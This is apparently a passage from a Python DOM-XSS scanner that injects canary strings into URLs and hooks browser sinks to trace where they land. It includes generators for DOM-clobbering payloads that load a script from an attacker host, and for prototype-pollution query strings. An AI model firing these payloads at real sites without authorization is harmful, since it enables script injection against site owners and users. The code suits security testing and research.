from __future__ import annotations

import base64
import json
import re
import secrets
from urllib.parse import parse_qsl, quote, unquote, urlencode, urlsplit, urlunsplit

COMMON_NAMES = ("q", "s", "search", "query", "keyword", "term", "id", "name", "p", "page",
                "lang", "redirect", "url", "next", "return", "returnurl", "returnto",
                "return_to", "redirect_uri", "goto", "dest", "target", "continue",
                "callback", "ref", "view", "msg", "message", "error", "text", "title",
                "html", "data", "r", "u", "link", "path", "file", "template", "tab")

STORE_KEYS = ("xpars", "q", "search", "s", "redirect", "ref", "lang", "id", "name", "msg",
              "data", "token", "next", "url", "returnurl", "callback", "hash", "value",
              "user", "username", "theme", "config", "settings", "state")

HTML_SINKS = ("innerHTML", "outerHTML", "insertAdjacentHTML", "document.write",
              "document.writeln", "createContextualFragment", "srcdoc",
              "parseFromString")
JS_SINKS = ("eval", "Function", "setTimeout", "setInterval", "setAttribute:on",
            "pageerror")
URL_SINKS = ("location", "href", "src", "action", "formaction", "window.open",
             "setAttribute:href", "setAttribute:src", "setAttribute:action",
             "setAttribute:formaction", "setAttribute:data")

PARAM_NAME_RES = (
    re.compile(r"""(?:searchParams|URLSearchParams\([^)]*\))\s*\.\s*(?:get|getAll|has)\(\s*["'`]([A-Za-z0-9_.\-\[\]]{1,40})["'`]"""),
    re.compile(r"""getParameter(?:ByName)?\(\s*["'`]([A-Za-z0-9_.\-\[\]]{1,40})["'`]"""),
    re.compile(r"""getQueryParam\w*\(\s*["'`]([A-Za-z0-9_.\-\[\]]{1,40})["'`]"""),
    re.compile(r"""[?&]([A-Za-z0-9_.\-]{1,40})=(?:["'`]|\s*\+)"""),
    re.compile(r"""\[(?:\?&|&\?|\\?\?&|&\\?\?)\]\(?([A-Za-z0-9_.\-]{1,40})="""),
    re.compile(r"""["'`][?&#]([A-Za-z0-9_.\-]{1,40})=["'`]"""),
    re.compile(r"""(?:split|indexOf|includes|startsWith)\(\s*["'`][?&#]?([A-Za-z0-9_.\-]{1,40})=["'`]"""),
    re.compile(r"""\[\s*["'`]([A-Za-z_][A-Za-z0-9_.\-]{1,39})["'`]\s*,[^\]\n]{0,80}\]\s*\.\s*join\(\s*["'`]=["'`]\s*\)"""),
    re.compile(r"""["'`][?&]["'`]\s*\+\s*["'`]([A-Za-z_][A-Za-z0-9_.\-]{1,39})=?["'`]"""),
    re.compile(r"""\.(?:set|append)\(\s*["'`]([A-Za-z_][A-Za-z0-9_.\-]{1,39})["'`]\s*,"""),
    re.compile(r"""\$route\.query\.([A-Za-z0-9_]{1,40})"""),
    re.compile(r"""\bquery(?:Params)?\[\s*["'`]([A-Za-z0-9_.\-]{1,40})["'`]\s*\]"""),
)
INPUT_NAME_RE = re.compile(r"""<(?:input|textarea|select)\b[^>]*\bname\s*=\s*["']?([A-Za-z0-9_.\-\[\]]{1,40})""",
                           re.IGNORECASE)


USP_OBJ_RE = re.compile(r"URLSearchParams\(\s*\{([^}]{1,600})\}")
USP_KEY_RE = re.compile(r"""["'`]?([A-Za-z_][\w\-]{0,39})["'`]?\s*:\s*(?:["'`]([^"'`\n]{0,30})["'`])?""")
QS_LIT_RE = re.compile(r"""[?&]([A-Za-z0-9_.\-]{1,40})=([A-Za-z0-9_\-]{1,20})(?=[&"'`#\s<])""")
FIXED_MAX = 4


def mine_param_values(text):
    names = []
    fixed = {}
    blob = text or ""
    for m in USP_OBJ_RE.finditer(blob):
        for k in USP_KEY_RE.finditer(m.group(1)):
            if k.group(1) not in names:
                names.append(k.group(1))
            if k.group(2) and k.group(1) not in fixed and len(fixed) < FIXED_MAX:
                fixed[k.group(1)] = k.group(2)
    for m in QS_LIT_RE.finditer(blob):
        if m.group(1) not in names:
            names.append(m.group(1))
        if m.group(1) not in fixed and len(fixed) < FIXED_MAX:
            fixed[m.group(1)] = m.group(2)
    return names[:40], fixed


COMMENT_RE = re.compile(r"<!--(.{0,600}?)-->", re.DOTALL)
HINT_RE = re.compile(r"(?<![\w.\-/\"'])([A-Za-z_][A-Za-z0-9_\-]{1,39})=([A-Za-z0-9_\-]{1,20})(?![\w\"'])")
HINT_DENY = ("class", "id", "href", "src", "style", "type", "name", "value", "rel", "content",
             "charset", "lang", "width", "height", "alt", "title", "role", "method", "action",
             "target", "for", "placeholder", "version", "encoding", "xmlns", "if", "endif")
HINT_MAX = 3


def mine_comment_hints(text):
    out = {}
    for m in COMMENT_RE.finditer(text or ""):
        for h in HINT_RE.finditer(m.group(1)):
            k = h.group(1)
            if k.lower() in HINT_DENY or k.lower().startswith(("data-", "aria-")):
                continue
            if k not in out:
                out[k] = h.group(2)
            if len(out) >= HINT_MAX:
                return out
    return out


GADGET_ATTR_RES = (
    re.compile(r"\[\s*data-([a-z0-9][a-z0-9\-]{0,40})"),
    re.compile(r"(?:get|has)Attribute\(\s*[\"']data-([a-z0-9][a-z0-9\-]{0,40})[\"']"),
    re.compile(r"\.(?:data|attr)\(\s*[\"'](?:data-)?([a-z][a-z0-9\-]{0,40})[\"']\s*\)"),
)
GADGET_DATASET_RE = re.compile(r"\.dataset\s*(?:\.\s*([A-Za-z_$][\w$]{0,40})"
                               r"|\[\s*[\"']([A-Za-z_$][\w$]{0,40})[\"']\s*\])")
GADGET_ATTR_MAX = 8


def attr_gadget_names(text):
    out = []
    t = (text or "")[:1500000]
    for rx in GADGET_ATTR_RES:
        for m in rx.finditer(t):
            n = m.group(1).lower()
            if n not in out:
                out.append(n)
    for m in GADGET_DATASET_RE.finditer(t):
        camel = m.group(1) or m.group(2)
        n = re.sub(r"([A-Z])", lambda x: "-" + x.group(1).lower(), camel)
        if n not in out:
            out.append(n)
    return out[:GADGET_ATTR_MAX]


CLOBBER_SKIP = frozenset((
    "location", "document", "navigator", "console", "localStorage", "sessionStorage",
    "history", "JSON", "Math", "performance", "screen", "parent", "top", "opener", "frames",
    "crypto", "chrome", "jQuery", "$", "angular", "React", "Vue", "window", "self",
    "globalThis", "Object", "Array", "String", "Number", "Date", "Promise", "Symbol",
    "event", "name", "length", "origin", "this", "module", "exports", "require", "define",
    "undefined", "null", "dataLayer", "google", "ga", "gtag", "fetch", "XMLHttpRequest",
    "addEventListener", "setTimeout", "requestAnimationFrame", "getComputedStyle",
    "matchMedia", "innerWidth", "innerHeight", "scrollY", "pageYOffset", "onload",
))
CLOBBER_ALIAS_RE = re.compile(
    r"(?:var|let|const)\s+([A-Za-z_$][\w$]{0,40})\s*=\s*(?:(?:window|self|globalThis)\s*\.\s*)?"
    r"([A-Za-z_$][\w$]{0,40})\s*\|\|")
CLOBBER_GLOBAL_RES = (
    re.compile(r"(?:window|self|globalThis)\s*\.\s*([A-Za-z_$][\w$]{0,40})\s*(?:\|\||&&|\?|\))"),
    re.compile(r"typeof\s+(?:window\s*\.\s*)?([A-Za-z_$][\w$]{0,40})\s*[!=]==?\s*''"),
    re.compile(r"(?:window|self|globalThis)\s*\.\s*([A-Za-z_$][\w$]{0,40})\s*\.\s*[A-Za-z_$]"),
)
CLOBBER_GLOBALS = 6
CLOBBER_PROPS = 4


def clobber_targets(text):
    t = re.sub(r"\"[^\"\n]*\"|'[^'\n]*'", "''", (text or "")[:800000])
    aliases = {}
    order = []
    for m in CLOBBER_ALIAS_RE.finditer(t):
        alias, g = m.group(1), m.group(2)
        if g in CLOBBER_SKIP:
            continue
        aliases.setdefault(g, set()).add(alias)
        if g not in order:
            order.append(g)
    for rx in CLOBBER_GLOBAL_RES:
        for m in rx.finditer(t):
            g = m.group(1)
            if g in CLOBBER_SKIP or g in order:
                continue
            order.append(g)
    out = []
    for g in order[:CLOBBER_GLOBALS]:
        props = []
        for nm in [g] + sorted(aliases.get(g, ())):
            for m in re.finditer(r"(?<![\w$.])" + re.escape(nm)
                                 + r"\s*\.\s*([A-Za-z_$][\w$]{0,40})(?!\s*\()", t):
                p = m.group(1)
                if p not in props:
                    props.append(p)
            for m in re.finditer(r"\.\s*" + re.escape(nm)
                                 + r"\s*\.\s*([A-Za-z_$][\w$]{0,40})(?!\s*\()", t):
                p = m.group(1)
                if p not in props:
                    props.append(p)
        out.append((g, props[:CLOBBER_PROPS]))
    return out


def clobber_payloads(targets, m):
    u = "https://%s/%s/x.js" % (ATTACKER_HOST, m)
    two = ['<img name="currentScript" src="%s">' % u]
    one = []
    for g, props in targets:
        if props:
            two.append('<a id="%s"></a>' % g)
            for p in props:
                two.append('<a id="%s" name="%s" href="%s"></a>' % (g, p, u))
        one.append('<a id="%s" href="%s"></a>' % (g, u))
    out = ["".join(two)]
    if one:
        out.append("".join(one))
    return out


TEMPLATE_WRAPS = (("{{", "}}"), ("[[", "]]"), ("${", "}"), ("#{", "}"), ("<%=", "%>"),
                  ("{%", "%}"), ("[%", "%]"))
_SCRIPT_BLOCK_RE = re.compile(r"<(script|style)\b[^>]*>.*?</\1\s*>", re.IGNORECASE | re.DOTALL)


def template_wraps(doc_text, script_text=""):
    doc = doc_text or ""
    markup = _SCRIPT_BLOCK_RE.sub(" ", doc)
    code = doc + "\n" + (script_text or "")
    out = []
    for a, b in TEMPLATE_WRAPS:
        if a == "{{":
            hit = a in code or "\\{\\{" in code
        else:
            hit = (a in markup and b in markup[markup.find(a) + len(a):]) \
                or any((q + a + q) in code and (q + b + q) in code for q in "\"'`")
        if hit:
            out.append((a, b))
    return out


def mine_param_names(text, limit=60):
    out = []
    seen = set()
    for n in mine_param_values(text)[0]:
        if n not in seen:
            seen.add(n)
            out.append(n)
    for rx in PARAM_NAME_RES + (INPUT_NAME_RE,):
        for m in rx.finditer(text or ""):
            n = m.group(1)
            if n and n not in seen:
                seen.add(n)
                out.append(n)
                if len(out) >= limit:
                    return out
    return out


HOOK_JS = r"""
(() => {
  if (window.__xtHooked) return;
  window.__xtHooked = true;
  window.__xt = window.__xt || [];
  const PFX = __PFX__;
  const has = (v) => {
    try { const s = (typeof v === 'string') ? v : String(v); return s.indexOf(PFX) >= 0 ? s : null; }
    catch (e) { return null; }
  };
  const rec = (sink, v) => {
    const s = has(v);
    if (s === null) return;
    try {
      const kinds = {};
      let i = s.indexOf(PFX);
      let n = 0;
      while (i >= 0 && n < 5) {
        const kd = s.charAt(i + PFX.length);
        if (!kinds[kd]) {
          kinds[kd] = 1;
          n++;
          const r = {sink: sink, val: s.slice(Math.max(0, i - 120), i + 160), pos: i,
                     lead: s.slice(0, i).trim().length, ph: window.__xdphase || 'auto'};
          const lt = s.lastIndexOf('<', i);
          if (lt >= 0 && lt > s.lastIndexOf('>', i)) {
            let q = '';
            for (let j = lt; j < i; j++) {
              const ch = s.charAt(j);
              if (q) { if (ch === q) q = ''; }
              else if (ch === '"' || ch === "'") q = ch;
            }
            r.aq = q;
          }
          if (n > 1) r.x = 1;
          window.__xt.push(r);
          try { console.debug('__xt:' + JSON.stringify(r)); } catch (e) {}
        }
        i = s.indexOf(PFX, i + PFX.length);
      }
    } catch (e) {}
  };
  const wrapSetter = (proto, prop, name) => {
    try {
      const d = Object.getOwnPropertyDescriptor(proto, prop);
      if (!d || !d.set) return;
      Object.defineProperty(proto, prop, {
        configurable: true, enumerable: d.enumerable,
        get: d.get,
        set: function (v) { rec(name, v); return d.set.call(this, v); }
      });
    } catch (e) {}
  };
  const wrapMethod = (obj, prop, name, argi) => {
    try {
      const orig = obj[prop];
      if (typeof orig !== 'function') return;
      obj[prop] = function () {
        try { rec(name, arguments[argi]); } catch (e) {}
        return orig.apply(this, arguments);
      };
    } catch (e) {}
  };
  window.__xtn = window.__xtn || [];
  window.__xtm = window.__xtm || [];
  window.__xts = window.__xts || {l: [], e: [], c: false};
  try {
    const gi = Storage.prototype.getItem;
    Storage.prototype.getItem = function (k) {
      try {
        const kind = (this === window.sessionStorage) ? 'e' : 'l';
        const n = String(k);
        if (window.__xts[kind].indexOf(n) < 0 && window.__xts[kind].length < 40)
          window.__xts[kind].push(n);
      } catch (e) {}
      return gi.apply(this, arguments);
    };
  } catch (e) {}
  window.__xtw = window.__xtw || [];
  const recw = (kind, n, v) => {
    const s = has(v);
    if (s === null) return;
    try {
      const i = s.indexOf(PFX);
      const r = {k: kind, n: String(n).slice(0, 80), val: s.slice(Math.max(0, i - 40), i + 80)};
      if (window.__xtw.length < 40) window.__xtw.push(r);
      try { console.debug('__xtw:' + JSON.stringify(r)); } catch (e) {}
    } catch (e) {}
  };
  try {
    const si = Storage.prototype.setItem;
    Storage.prototype.setItem = function (k, v) {
      try { recw((this === window.sessionStorage) ? 'e' : 'l', k, v); } catch (e) {}
      return si.apply(this, arguments);
    };
  } catch (e) {}
  try {
    const cd = Object.getOwnPropertyDescriptor(Document.prototype, 'cookie');
    if (cd && cd.get && cd.configurable) {
      Object.defineProperty(Document.prototype, 'cookie', {
        get() { try { window.__xts.c = true; } catch (e) {} return cd.get.call(this); },
        set(v) {
          try { const s = String(v); recw('c', s.split('=')[0].trim(), s); } catch (e) {}
          return cd.set.call(this, v);
        }, configurable: true, enumerable: cd.enumerable});
    }
  } catch (e) {}
  try {
    const ael = EventTarget.prototype.addEventListener;
    EventTarget.prototype.addEventListener = function (t, fn) {
      try {
        if (t === 'message' && this === window && window.__xtm.length < 12) {
          const src = (typeof fn === 'function') ? Function.prototype.toString.call(fn)
            : (fn && typeof fn.handleEvent === 'function'
               ? Function.prototype.toString.call(fn.handleEvent) : '');
          if (src) window.__xtm.push(src.slice(0, 8000));
        }
      } catch (e) {}
      return ael.apply(this, arguments);
    };
  } catch (e) {}
  try {
    ['get', 'getAll', 'has'].forEach((m) => {
      const o = URLSearchParams.prototype[m];
      URLSearchParams.prototype[m] = function (n) {
        try {
          const k = String(n);
          if (window.__xtn.indexOf(k) < 0 && window.__xtn.length < 80) {
            window.__xtn.push(k);
            try { console.debug('__xtn:' + k); } catch (e) {}
          }
        } catch (e) {}
        return o.apply(this, arguments);
      };
    });
  } catch (e) {}
  wrapSetter(Element.prototype, 'innerHTML', 'innerHTML');
  wrapSetter(Element.prototype, 'outerHTML', 'outerHTML');
  try { wrapSetter(ShadowRoot.prototype, 'innerHTML', 'innerHTML'); } catch (e) {}
  wrapMethod(Element.prototype, 'insertAdjacentHTML', 'insertAdjacentHTML', 1);
  try { if (Element.prototype.setHTMLUnsafe) wrapMethod(Element.prototype, 'setHTMLUnsafe', 'innerHTML', 0); } catch (e) {}
  try { if (window.ShadowRoot && ShadowRoot.prototype.setHTMLUnsafe) wrapMethod(ShadowRoot.prototype, 'setHTMLUnsafe', 'innerHTML', 0); } catch (e) {}
  wrapMethod(Document.prototype, 'write', 'document.write', 0);
  wrapMethod(Document.prototype, 'writeln', 'document.writeln', 0);
  wrapMethod(Range.prototype, 'createContextualFragment', 'createContextualFragment', 0);
  wrapMethod(DOMParser.prototype, 'parseFromString', 'parseFromString', 0);
  wrapSetter(HTMLIFrameElement.prototype, 'srcdoc', 'srcdoc');
  wrapSetter(HTMLIFrameElement.prototype, 'src', 'src');
  try { wrapSetter(HTMLFrameElement.prototype, 'src', 'src'); } catch (e) {}
  try { wrapSetter(HTMLBaseElement.prototype, 'href', 'base.href'); } catch (e) {}
  try {
    const of = window.fetch;
    if (typeof of === 'function') window.fetch = function (i) {
      try { rec('fetch', (typeof i === 'string') ? i : (i && (i.url || i.href))); } catch (e) {}
      return of.apply(this, arguments);
    };
  } catch (e) {}
  try {
    const xo = XMLHttpRequest.prototype.open;
    XMLHttpRequest.prototype.open = function (m, u) {
      try { rec('xhr.open', (typeof u === 'string') ? u : (u && u.href)); } catch (e) {}
      return xo.apply(this, arguments);
    };
  } catch (e) {}
  wrapSetter(HTMLScriptElement.prototype, 'src', 'src');
  wrapSetter(HTMLScriptElement.prototype, 'text', 'eval');
  wrapSetter(HTMLScriptElement.prototype, 'textContent', 'eval');
  wrapSetter(HTMLAnchorElement.prototype, 'href', 'href');
  wrapSetter(HTMLAreaElement.prototype, 'href', 'href');
  wrapSetter(HTMLFormElement.prototype, 'action', 'action');
  wrapSetter(HTMLButtonElement.prototype, 'formAction', 'formaction');
  wrapSetter(HTMLInputElement.prototype, 'formAction', 'formaction');
  wrapSetter(HTMLObjectElement.prototype, 'data', 'src');
  wrapSetter(HTMLEmbedElement.prototype, 'src', 'src');
  try {
    const sa = Element.prototype.setAttribute;
    Element.prototype.setAttribute = function (n, v) {
      try {
        const ln = String(n || '').toLowerCase();
        if (ln.slice(0, 2) === 'on') rec('setAttribute:on', v);
        else if (['href', 'src', 'action', 'formaction', 'data', 'srcdoc', 'xlink:href'].indexOf(ln) >= 0)
          rec(ln === 'srcdoc' ? 'srcdoc' : 'setAttribute:' + (ln === 'xlink:href' ? 'href' : ln), v);
      } catch (e) {}
      return sa.apply(this, arguments);
    };
  } catch (e) {}
  try {
    const sn = Element.prototype.setAttributeNS;
    Element.prototype.setAttributeNS = function (ns, n, v) {
      try {
        const ln = String(n || '').toLowerCase().replace(/^xlink:/, '');
        if (ln.slice(0, 2) === 'on') rec('setAttribute:on', v);
        else if (['href', 'src', 'action', 'formaction', 'data'].indexOf(ln) >= 0)
          rec('setAttribute:' + ln, v);
      } catch (e) {}
      return sn.apply(this, arguments);
    };
  } catch (e) {}
  try {
    const OF = window.Function;
    const NF = function () {
      try { rec('Function', Array.prototype.join.call(arguments, ',')); } catch (e) {}
      return OF.apply(this, arguments);
    };
    NF.prototype = OF.prototype;
    window.Function = NF;
  } catch (e) {}
  window.__xtt = window.__xtt || 0;
  ['setTimeout', 'setInterval'].forEach((fn) => {
    try {
      const o = window[fn];
      window[fn] = function (h, d) {
        if (typeof h === 'string') rec(fn, h);
        try {
          const ms = Number(d) || 0;
          const now = performance.now();
          if (fn === 'setTimeout' && ms > 0 && ms <= 6000 && now < 2500)
            window.__xtt = Math.max(window.__xtt || 0, now + ms);
        } catch (e) {}
        return o.apply(this, arguments);
      };
    } catch (e) {}
  });
  try {
    const rd = Object.getOwnPropertyDescriptor(Document.prototype, 'referrer');
    if (rd && rd.get) Object.defineProperty(Document.prototype, 'referrer', {
      configurable: true, enumerable: rd.enumerable,
      get: function () { window.__xtref = 1; return rd.get.call(this); }
    });
  } catch (e) {}
  try {
    const oe = window.eval;
    window.eval = function (x) { rec('eval', x); return oe(x); };
  } catch (e) {}
  try {
    const oo = window.open;
    window.open = function (u) { rec('window.open', u); return null; };
  } catch (e) {}
})();
"""

FRAMEWORK_JS = r"""
() => {
  try {
    if (window.angular || window.Vue || window.__VUE__) return true;
    if (document.querySelector('[ng-app],[data-ng-app],.ng-scope,[ng-controller],[data-v-app],[v-cloak],[data-server-rendered]')) return true;
  } catch (e) {}
  return false;
}
"""


def new_prefix():
    return "xt" + secrets.token_hex(3)


WRITER_KINDS = ("q", "f", "h", "k", "s", "p")

STORE_SNAP_JS = r"""(pfx) => {
  const out = [];
  const cut = (s) => { const i = s.indexOf(pfx); return s.slice(Math.max(0, i - 40), i + 80); };
  const scan = (st, kind) => {
    try {
      for (let i = 0; i < st.length && out.length < 40; i++) {
        const k = st.key(i);
        const v = String(st.getItem(k));
        if (v.indexOf(pfx) >= 0) out.push({k: kind, n: String(k).slice(0, 80), val: cut(v)});
      }
    } catch (e) {}
  };
  scan(window.localStorage, 'l');
  scan(window.sessionStorage, 'e');
  try {
    for (const part of String(document.cookie).split(';')) {
      let v = part;
      try { v = decodeURIComponent(part); } catch (e) {}
      if (v.indexOf(pfx) >= 0 && out.length < 40)
        out.push({k: 'c', n: part.split('=')[0].trim().slice(0, 80), val: cut(v)});
    }
  } catch (e) {}
  return out;
}"""


def writes_from(plan, console_lines):
    out = []
    for line in console_lines or []:
        if not line.startswith("__xtw:"):
            continue
        try:
            r = json.loads(line[6:])
        except Exception:
            continue
        val = r.get("val") or ""
        for c, src in plan.canaries.items():
            if c in val and src[0] in WRITER_KINDS:
                out.append({"kind": r.get("k"), "key": r.get("n"), "source": src})
                break
    return out


def hook_script(prefix):
    return HOOK_JS.replace("__PFX__", json.dumps(prefix))


WHOLE_HEAD = 40


class Plan:

    def __init__(self, url, extra_names=None, max_query=1800, common=True, max_hash=900):
        self.url = url.split("#")[0]
        self.frag = url.split("#", 1)[1] if "#" in url else ""
        self.prefix = new_prefix()
        self.canaries = {}
        self.n = 0
        parts = urlsplit(self.url)
        self.parts = parts
        try:
            existing = [k for k, _ in parse_qsl(parts.query, keep_blank_values=True)]
        except Exception:
            existing = []
        names = []
        for k in existing + list(extra_names or []) + (list(COMMON_NAMES) if common else []):
            if k and k not in names:
                names.append(k)
        self.hash_names = []
        hl = 0
        for k in list(extra_names or []) + list(COMMON_NAMES):
            if not k or k in self.hash_names:
                continue
            hl += len(k) + 16
            if hl > max_hash:
                break
            self.hash_names.append(k)
        self.query_names = []
        length = 0
        for k in names:
            length += len(k) + 16
            if length > max_query:
                break
            self.query_names.append(k)
        self.frag_names = []
        if "?" in self.frag:
            try:
                self.frag_names = [k for k, _ in parse_qsl(self.frag.split("?", 1)[1],
                                                           keep_blank_values=True)]
            except Exception:
                self.frag_names = []

    def canary(self, kind, name):
        self.n += 1
        c = "%s%s%dz" % (self.prefix, kind, self.n)
        self.canaries[c] = (kind, name)
        return c

    def build(self, value_for=None):
        qv = []
        for k in self.query_names:
            qv.append((k, value_for("q", k) if value_for else self.canary("q", k)))
        query = urlencode(qv, quote_via=quote, safe="")
        if self.frag_names:
            route = self.frag.split("?", 1)[0]
            fv = [(k, value_for("f", k) if value_for else self.canary("f", k))
                  for k in self.frag_names]
            frag = route + "?" + urlencode(fv, quote_via=quote, safe="")
        elif self.frag.startswith("/") or self.frag.startswith("!/"):
            fv = [(k, value_for("f", k) if value_for else self.canary("f", k))
                  for k in self.hash_names[:12]]
            frag = self.frag + "?" + urlencode(fv, quote_via=quote, safe="")
        else:
            head = value_for("h", "#") if value_for else self.canary("h", "#")
            kv = [(k, value_for("k", k) if value_for else self.canary("k", k))
                  for k in self.hash_names]
            frag = head + "&" + "&".join("%s=%s" % (quote(k, safe=""), frag_quote(v))
                                         for k, v in kv)
        self.last_query = query
        self.last_frag = frag
        return urlunsplit((self.parts.scheme, self.parts.netloc, self.parts.path, query, frag))

    def whole(self, text):
        t = unquote(text or "")
        out = []
        q = unquote(getattr(self, "last_query", "") or "")
        f = unquote(getattr(self, "last_frag", "") or "")
        if len(q) >= 12 and q[:WHOLE_HEAD] in t and ("?" + q[:WHOLE_HEAD]) not in t:
            out.append(("s", "?"))
        if len(f) >= 12 and f[:WHOLE_HEAD] in t and ("#" + f[:WHOLE_HEAD]) not in t:
            out.append(("h", "#"))
        return out

    def which(self, text):
        t = text or ""
        return [src for c, src in self.canaries.items() if c in t]


STRUCT_LEAVES = 6
PP_PROPS = 40
KEEP_HINT_RE = re.compile(r"(?:indexOf|includes|startsWith|endsWith|match|test|search)\s*\(\s*"
                          r"(?:window\.|document\.)?(?:location\.(?:host|hostname|origin)|"
                          r"document\.domain|domain)|location\.(?:host|hostname|origin)\s*\)")
PP_HINT_RE = re.compile(r"URLSearchParams|location\s*\.\s*(?:search|hash|href)|deparam|parseQuery"
                        r"|querystring|\bqs\b|extend\(|merge\(|assign\(")


def decode_structured(value):
    v = (value or "").strip()
    if len(v) < 2 or len(v) > 8000:
        return None
    if v[:3].lower() in ("%7b", "%5b"):
        inner = unquote(v)
        dec = decode_structured(inner) if inner != v else None
        return ("u:" + dec[0], dec[1]) if dec else None
    if v[:1] in "{[":
        try:
            obj = json.loads(v)
        except Exception:
            return None
        return ("json", obj) if leaf_paths(obj) else None
    if not re.fullmatch(r"[A-Za-z0-9+/_\-]{8,}={0,2}", v):
        return None
    urlsafe = "-" in v or "_" in v
    try:
        raw = (base64.urlsafe_b64decode if urlsafe else base64.b64decode)(v + "=" * (-len(v) % 4))
        text = raw.decode("utf-8")
    except Exception:
        return None
    if text[:1] not in "{[":
        return None
    try:
        obj = json.loads(text)
    except Exception:
        return None
    if not leaf_paths(obj):
        return None
    return ("b64u" if urlsafe else "b64") + ("" if v.endswith("=") or len(v) % 4 == 0 else "n"), obj


def leaf_paths(obj, limit=STRUCT_LEAVES):
    out = []

    def walk(v, path, depth):
        if len(out) >= limit or depth > 5:
            return
        if isinstance(v, str):
            out.append(path)
        elif isinstance(v, dict):
            for k, x in list(v.items())[:40]:
                walk(x, path + (k,), depth + 1)
        elif isinstance(v, list):
            for i, x in enumerate(v[:6]):
                walk(x, path + (i,), depth + 1)

    walk(obj, (), 0)
    return out


def set_leaves(obj, values):
    def walk(v, path):
        if path in values:
            return values[path]
        if isinstance(v, dict):
            return {k: walk(x, path + (k,)) for k, x in v.items()}
        if isinstance(v, list):
            return [walk(x, path + (i,)) for i, x in enumerate(v)]
        return v

    return walk(obj, ())


def encode_structured(enc, obj):
    if enc.startswith("u:"):
        return quote(encode_structured(enc[2:], obj), safe="")
    text = json.dumps(obj, ensure_ascii=False, separators=(",", ":"))
    if enc == "json":
        return text
    fn = base64.urlsafe_b64encode if enc.startswith("b64u") else base64.b64encode
    out = fn(text.encode("utf-8")).decode("ascii")
    return out.rstrip("=") if enc.endswith("n") else out


def struct_params(url):
    out = {}
    try:
        pairs = parse_qsl(urlsplit(url.split("#")[0]).query, keep_blank_values=True)
    except Exception:
        return out
    for k, v in pairs:
        dec = decode_structured(v)
        if dec and k not in out:
            out[k] = dec
    return out


def struct_name(param, path):
    return "%s\x1f%s" % (param, json.dumps(list(path)))


def struct_split(name):
    param, _, path = name.partition("\x1f")
    return param, tuple(json.loads(path or "[]"))


def struct_url(url, param, enc, obj, values):
    base, _, frag = url.partition("#")
    parts = urlsplit(base)
    new = encode_structured(enc, set_leaves(obj, values))
    qv = [(k, new if k == param else v)
          for k, v in parse_qsl(parts.query, keep_blank_values=True)]
    return urlunsplit((parts.scheme, parts.netloc, parts.path,
                       urlencode(qv, quote_via=quote, safe=""), frag))


def pp_url(url, values):
    base, _, frag = url.partition("#")
    parts = urlsplit(base)
    qs = []
    for prop, v in values.items():
        ev = quote(v, safe="")
        ep = quote(prop, safe="")
        qs.append("__proto__[%s]=%s" % (ep, ev))
        qs.append("__proto__.%s=%s" % (ep, ev))
        qs.append("constructor[prototype][%s]=%s" % (ep, ev))
        qs.append("constructor.prototype.%s=%s" % (ep, ev))
    query = "&".join(([parts.query] if parts.query else []) + qs)
    if not frag or "=" in frag:
        fs = [frag] if frag else []
        for p, v in values.items():
            ep = quote(p, safe="")
            fv = frag_quote(v)
            fs.append("__proto__[%s]=%s" % (ep, fv))
            fs.append("__proto__.%s=%s" % (ep, fv))
            fs.append("constructor[prototype][%s]=%s" % (ep, fv))
            fs.append("constructor.prototype.%s=%s" % (ep, fv))
        frag = "&".join(fs)
    return urlunsplit((parts.scheme, parts.netloc, parts.path, query, frag))


def frag_quote(v):
    return quote(v, safe="/:()'!*,;=?@$~[]{}|^\\")


def path_url(url, payload):
    base, _, frag = url.partition("#")
    parts = urlsplit(base)
    path = parts.path or "/"
    enc = quote(payload, safe="'()=,;:!*@$&+")
    return urlunsplit((parts.scheme, parts.netloc, path + enc, parts.query, frag))


ORIGIN_HINT_RE = re.compile(
    r"""origin\s*[)\]]?\s*\.\s*(?:indexOf|includes|endsWith|startsWith|search|match)\(\s*"""
    r"""["'`/]\^?(?:https?:(?:\\?/){2})?([A-Za-z0-9][A-Za-z0-9.\-]{2,80})""")


def mine_origin_hints(text, limit=4):
    out = []
    for m in ORIGIN_HINT_RE.finditer(text or ""):
        h = m.group(1).strip(".").lower()
        if h and h not in out:
            out.append(h)
            if len(out) >= limit:
                break
    return out


HANDLER_HOST_RE = re.compile(
    r"""https?\??:(?:\\?/){2}((?:[A-Za-z0-9\-]+\\?\.)+[A-Za-z]{2,10})"""
    r"""|["'`]((?:[A-Za-z0-9\-]+\.)+(?:com|org|net|gov|edu|io|int|mil|co|app|dev|[a-z]{2}))["'`]""")


ORIGIN_IDENT_RE = re.compile(
    r"""origin\s*\.\s*(?:match|search|indexOf|includes|startsWith|endsWith)\(\s*([A-Za-z_$][\w$.]{0,60})\s*[,)]"""
    r"""|([A-Za-z_$][\w$.]{0,60})\s*\.\s*(?:test|exec|indexOf|includes|has)\(\s*[\w$.]*origin\b"""
    r"""|origin\s*[!=]==?\s*([A-Za-z_$][\w$.]{0,60})"""
    r"""|([A-Za-z_$][\w$.]{0,60})\s*[!=]==?\s*[\w$.]*\borigin\b""")


ORIGIN_LIT_RE = re.compile(
    r"""origin\s*\.\s*(?:indexOf|includes|startsWith|endsWith|search|match|lastIndexOf)\(\s*"""
    r"""(?:["'`]([^"'`\n]{2,80})["'`]|/((?:\\.|[^/\n]){2,80})/)"""
    r"""|/((?:\\.|[^/\n]){2,80})/[a-z]*\s*\.\s*(?:test|exec)\(\s*[\w$.]*origin\b""")


HOSTISH_LIT_RE = re.compile(
    r"""\.\s*(?:endsWith|includes|indexOf|startsWith|lastIndexOf)\(\s*["'`]"""
    r"""((?:https?://)?\.?[A-Za-z0-9\-]+(?:\.[A-Za-z0-9\-]+)+)["'`]"""
    r"""|[!=]==?\s*["'`]((?:https?://)?[A-Za-z0-9\-]+(?:\.[A-Za-z0-9\-]+)+)["'`]""")


def _partial_host(lit):
    h = re.sub(r"\\(.)", r"\1", lit or "")
    h = re.sub(r"^\^?(?:https?\??:)?/*", "", h).rstrip("$/")
    h = re.sub(r"[^A-Za-z0-9.\-]", "", h).strip(".-").lower()
    return h if len(h) >= 2 else ""


def mine_handler_hosts(text, limit=4, page_text=""):
    out = mine_origin_hints(text, limit)
    if "origin" not in (text or ""):
        return out
    for m in ORIGIN_LIT_RE.finditer(text):
        h = _partial_host(m.group(1) or m.group(2) or m.group(3))
        if h and h not in out and len(out) < limit:
            out.append(h)

    for m in HOSTISH_LIT_RE.finditer(text):
        h = _partial_host(m.group(1) or m.group(2))
        if h and "." in h and h not in out and len(out) < limit:
            out.append(h)

    def take(blob):
        for m in HANDLER_HOST_RE.finditer(blob):
